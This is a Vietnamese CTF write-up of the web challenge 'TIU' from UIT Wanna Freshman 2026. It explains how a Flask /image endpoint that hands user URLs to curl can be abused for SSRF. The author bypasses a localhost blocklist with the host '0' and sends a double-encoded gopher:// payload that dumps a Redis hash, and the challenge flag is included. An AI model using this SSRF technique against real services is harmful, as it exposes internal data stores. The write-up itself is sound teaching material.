---
title: "UIT Wanna Freshman 2026 — TIU"
date: 2026-12-14
draft: false
categories: ["CTF Writeups"]
tags: ["web", "wanna-freshman-2026"]
series: ["UIT Wanna Freshman 2026"]
math: false
toc: true
description: "Mục tiêu của bài này là đọc được giá trị flags trong Redis."
---
## Challenge

| Field | Details |
| :--- | :--- |
| **Name** | `TIU` |
| **Category** | `Web` |
| **Author** | `Winky` |
| **Competition** | `UIT Wanna Freshman 2026` |
| **Target** | `http://45.122.249.68:10330/` |
| **Stack** | `Flask app` |
| **Date Solved** | `14/12/2026` |

## Goal

`init.py`

```python
def main():
    client = redis.Redis.from_url(REDIS_URL, decode_responses=True)

    if not client.exists("posts"):
        client.set("posts", json.dumps(POSTS, ensure_ascii=False))

    if not client.exists("flags"):
        client.hset("flags", secrets.token_hex(8), FLAG)

```

- Mục tiêu của bài này là đọc được giá trị `flags` trong Redis.
- Theo `Dockerfile` và `entrypoint.sh`, Redis chạy cùng container với app, bind `127.0.0.1:6379` và không đặt mật khẩu, nên ta phải đi qua SSRF của app để tới được Redis.

## First look
`app.py`

```python
@app.get("/")
def index():
    try:
        posts = json.loads(cache.get("posts") or "[]")
    except redis.RedisError:
        posts = []

    return render_template("index.html", posts=posts)


@app.get("/image")
def image():
    url = request.args.get("url")
    if not url:
        return {"error": "missing url parameter"}, 400

    if is_blocked(url):
        return {"error": "url blocked"}, 403

    p = subprocess.run(["curl", "-s", "--max-time", "5", "-w", "%{stderr}%{http_code}|%{content_type}", "--", url], capture_output=True)
    code, _, ctype = p.stderr.decode().partition("|")

    if not p.stdout and not ctype:
        return {"error": "curl failed"}, 502

    return p.stdout, int(code) if code.isdigit() and int(code) > 0 else 200, {"Content-Type": ctype or "application/octet-stream"}

```

- Đầu tiên mình đọc codebase trong file `app.py`, thấy có endpoint `/image` nhận vào tham số `url` và thực hiện một câu lệnh curl thông qua hàm `subprocess.run`. Mình nghĩ ngay tới lỗ hổng `SSRF`.

![alt text](image.png)

- Ứng dụng sử dụng hàm `is_blocked` để lọc các cách viết khác nhau của địa chỉ localhost:

```python
BLOCKED = ("localhost", "0.0.0.0", "::1", "127.", "0177.", "0x7f", "::ffff:", "0:0:0:0:0:0:0:1", "2130706433", "017700000001")

def is_blocked(url):
    host = urlparse(url).hostname
    if not host:
        return True
    host = host.lower()
    return any(blocked in host for blocked in BLOCKED)
```

- Tuy nhiên hàm này chỉ so khớp chuỗi con trên `hostname`, không kiểm tra scheme và cũng không resolve DNS. Vì vậy bộ blacklist này vẫn chưa đầy đủ và ta có thể dễ dàng bypass bằng các cách viết khác của localhost, có thể tham khảo [tại đây](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Request%20Forgery/README.md). Ở đây mình sử dụng `0` — `0` tương đương `0.0.0.0`, được route về local, và chuỗi `"0"` không nằm trong blacklist.

![alt text](image-1.png)

- Ảnh trên cho thấy filter không chặn `0` (nếu bị chặn sẽ trả `url blocked`). Curl trả `failed` do port 80 không có service nào chạy

## Deadend

- Vấn đề đầu tiên mình gặp phải khi giải bài này là mình chưa biết cách tương tác với Redis. Redis dùng giao thức RESP chứ không phải HTTP, nên ta không thể gửi một request HTTP thông thường để chạy lệnh Redis. Nếu curl gửi HTTP tới port 6379, Redis sẽ hiểu đó là inline command và trả lỗi, không thực thi được `HGETALL`.

- Tham khảo [bài viết này](https://github.com/transilienceai/communitytools/blob/main/skills/injection/reference/scenarios/nosql/redis-ssrf-gopher.md) mình biết tới giao thức gopher. Gopher cho phép gửi byte thô tới server nên có thể dựng đúng câu lệnh Redis.

![alt text](image-2.png)

- Trong URL `gopher://host:port/_SELECTOR`, ký tự `_` ngay sau dấu `/` là gopher item type; curl sẽ bỏ ký tự này, URL-decode phần selector rồi tự thêm `\r\n` ở cuối. Nhờ vậy `_INFO` được gửi thành `INFO\r\n`, đúng định dạng inline command của Redis. Output `INFO` xác nhận `redis_version:7.2.0`, `tcp_port:6379`, `bind=127.0.0.1` và không thấy `requirepass`.

![alt text](image-4.png)

## Exploit

- Flag trong bài này được tạo ra bằng hàm `hset` với `key` là `flags`, `field` là một chuỗi hex bí mật do `secrets.token_hex(8)` sinh ra (8 byte → **16 ký tự hex**), `value` là giá trị của flag.

- Ta không thể sử dụng `HGET` để lấy flag vì không biết giá trị của `field`, mình tìm thấy một hàm khác là hàm [`HGETALL`](https://redis.io/docs/latest/commands/hgetall/), hàm này trả về tất cả các trường và giá trị được lưu tại key mà không cần biết giá trị của `field`.

- Payload:


```bash
curl -s 'http://45.122.249.68:10330/image?url=gopher://0:6379/_HGETALL%2520flags'
```

![alt text](image-3.png)

- `%2520` là double URL encode của dấu cách vì giá trị `url` bị decode 2 lần: lần đầu ở Flask/Werkzeug khi đọc `request.args`, lần hai ở curl khi xử lý selector của gopher (`urlparse` chỉ tách hostname, không decode). Sau lần decode đầu, hostname vẫn là `0` nên không bị chặn; sau lần decode thứ hai, curl gửi `HGETALL flags\r\n` tới Redis.

- Output là RESP thô, đọc như sau:

```
*2
$16
4fe805170181e462
$18
W1{n1c3_7rY_d1ddy}
```

`*2` là array 2 phần tử; `$16` là field dài 16 byte; `$18` là flag dài 18 byte.

## Flag

```
W1{n1c3_7rY_d1ddy}
```
